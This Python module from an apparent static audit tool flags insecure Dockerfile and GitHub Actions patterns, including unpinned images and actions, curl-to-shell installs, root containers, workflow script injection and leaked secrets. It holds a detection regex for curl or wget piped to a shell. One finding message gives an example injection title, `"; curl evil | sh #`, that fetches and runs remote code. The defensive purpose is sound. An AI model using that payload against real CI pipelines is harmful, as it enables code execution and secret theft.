"""Dockerfiles and CI workflows (GitHub Actions).

Sources: Docker "Building best practices" docs, GitHub "Security hardening for GitHub Actions" docs, and the
OWASP Top 10 CI/CD Security Risks. Lenient line-based parsing: no YAML parser is needed.
"""
from __future__ import annotations

import re
from pathlib import PurePosixPath

from . import mk
from ..findings import Finding
from ..inventory import Inventory

DOCKERFILE = re.compile(r"(^|/)(Dockerfile|[^/]+\.dockerfile|Dockerfile\.[\w.-]+)$", re.I)
WORKFLOW = re.compile(r"(^|/)\.github/workflows/[^/]+\.ya?ml$", re.I)

# --- Dockerfile
FROM = re.compile(r"^\s*FROM\s+(?:--platform=\S+\s+)?(\S+)(?:\s+AS\s+(\S+))?", re.I)
CURL_PIPE = re.compile(r"\b(curl|wget)\b[^|;&]*\|\s*(sudo\s+)?(ba|z|da)?sh\b", re.I)
ADD_URL = re.compile(r"^\s*ADD\s+(--\S+\s+)*https?://", re.I)
APT = re.compile(r"\b(apt-get|apt)\s+install\b", re.I)


def _base_unpinned(image: str, stages: set[str]) -> str | None:
    if image.lower() in stages or image.lower() == "scratch" or image.startswith("$"):
        return None
    if "@sha256:" in image:
        return None
    name = image.split("/")[-1]
    if ":" not in name:
        return f"{image} has no tag: the build takes whatever \"latest\" is that day."
    if name.endswith(":latest"):
        return f"{image}: \"latest\" changes over time, so two builds of the same commit can differ."
    return None


def _dockerfile(fi) -> list[Finding]:
    out: list[Finding] = []
    lines = fi.lines()
    stages: set[str] = set()
    froms = 0
    user_after_last_from = False
    for n, raw in enumerate(lines, 1):
        line = raw.strip()
        m = FROM.match(line)
        if m:
            froms += 1
            user_after_last_from = False
            why = _base_unpinned(m.group(1), stages)
            if why:
                out.append(mk("sec.docker-unpinned", fi, n, why))
            if m.group(2):
                stages.add(m.group(2).lower())
            continue
        if re.match(r"^\s*USER\s+(?!root\b|0\b)\S+", line, re.I):
            user_after_last_from = True
        elif re.match(r"^\s*USER\s+(root|0)\b", line, re.I):
            user_after_last_from = False
        if CURL_PIPE.search(line):
            out.append(mk("sec.docker-curl-pipe", fi, n, "A script downloaded at build time is run without any "
                                                        "check: whoever controls that URL controls the image."))
        if ADD_URL.match(line):
            out.append(mk("sec.docker-add-url", fi, n, "ADD downloads a remote file with no checksum."))
        if APT.search(line):
            block = " ".join(x.strip() for x in lines[n - 1:n + 6])
            missing = [t for t, key in (("--no-install-recommends", "--no-install-recommends"),
                                        ("rm -rf /var/lib/apt/lists/*", "/var/lib/apt/lists")) if key not in block]
            if missing:
                out.append(mk("green.docker-image", fi, n, "Package install without " + " and ".join(missing)
                              + ": the image carries packages and caches it does not need."))
    if froms and not user_after_last_from:
        out.append(mk("sec.docker-root", fi, len(lines) if lines[-1:] != [""] else max(1, len(lines) - 1),
                      "No USER instruction in the final stage: the container runs as root.",
                      snippet=f"(file {fi.path}: no USER)"))
    return out


# --- GitHub Actions
USES = re.compile(r"^\s*-?\s*uses:\s*['\"]?([^@\s'\"]+)@([^\s'\"#]+)")
UNTRUSTED = re.compile(r"\$\{\{\s*(github\.event\.(issue\.(title|body)|pull_request\.(title|body|head\.ref|head\.label)|"
                       r"comment\.body|review\.body|review_comment\.body|head_commit\.(message|author\.(email|name))|"
                       r"commits\[\S*\]\.message|pages\[\S*\]\.page_name|discussion\.(title|body))|github\.head_ref)\s*\}\}")
SECRET_ECHO = re.compile(r"\b(echo|printf|cat)\b[^\n]*\$\{\{\s*secrets\.", re.I)
TRUSTED_OWNERS = ("actions/", "github/", "docker/", "./")


def _workflow(fi) -> list[Finding]:
    out: list[Finding] = []
    lines = fi.lines()
    text = fi.text() or ""
    in_run = False
    run_indent = 0
    for n, raw in enumerate(lines, 1):
        stripped = raw.strip()
        indent = len(raw) - len(raw.lstrip())
        m = USES.match(raw)
        if m:
            action, ref = m.group(1), m.group(2)
            if not action.startswith(TRUSTED_OWNERS) and not re.fullmatch(r"[0-9a-f]{40}", ref):
                out.append(mk("sec.ci-unpinned-action", fi, n, f"{action}@{ref}: a tag can be moved to other code "
                              "by the action's owner (or by whoever takes over the account)."))
        if re.match(r"^-?\s*run:\s*", stripped):
            in_run, run_indent = True, indent
        elif in_run and stripped and indent <= run_indent:
            in_run = False
        if (in_run or re.match(r"^-?\s*run:", stripped)) and UNTRUSTED.search(raw):
            out.append(mk("sec.ci-injection", fi, n, "Text controlled by whoever opens the issue or pull request is "
                          "pasted into a shell command: a title such as `\"; curl evil | sh #` runs in the CI."))
        if SECRET_ECHO.search(raw):
            out.append(mk("sec.ci-secret-echo", fi, n, "A secret is printed by a step: masking is best effort and "
                          "fails on transformed values."))
    if re.search(r"^\s*pull_request_target\s*:|on:\s*\[?[^\n]*pull_request_target", text, re.M) and \
            re.search(r"ref:\s*\$\{\{\s*github\.event\.pull_request\.head\.(sha|ref)", text):
        n = next((i for i, l in enumerate(lines, 1) if "github.event.pull_request.head" in l), 1)
        out.append(mk("sec.ci-pwn-request", fi, n, "pull_request_target runs with the repo's secrets and write "
                      "token, and this workflow checks out the pull request's code: a fork can run its code with them."))
    if not re.search(r"^permissions\s*:", text, re.M):
        out.append(mk("sec.ci-permissions", fi, 1, "No top-level permissions: the job token gets the repository "
                      "default, often read and write on everything.", snippet=f"(file {fi.path}: no permissions)"))
    elif re.search(r"^permissions\s*:\s*write-all", text, re.M):
        n = next((i for i, l in enumerate(lines, 1) if l.startswith("permissions")), 1)
        out.append(mk("sec.ci-permissions", fi, n, "permissions: write-all gives the token every write right."))
    return out


def run(inv: Inventory, axis: str) -> list[Finding]:
    out: list[Finding] = []
    for fi in inv.files:
        if not fi.is_text or not fi.text():
            continue
        p = PurePosixPath(fi.path).as_posix()
        if DOCKERFILE.search(p):
            out.extend(_dockerfile(fi))
        elif WORKFLOW.search(p):
            out.extend(_workflow(fi))
    return [f for f in out if f.axis == axis]
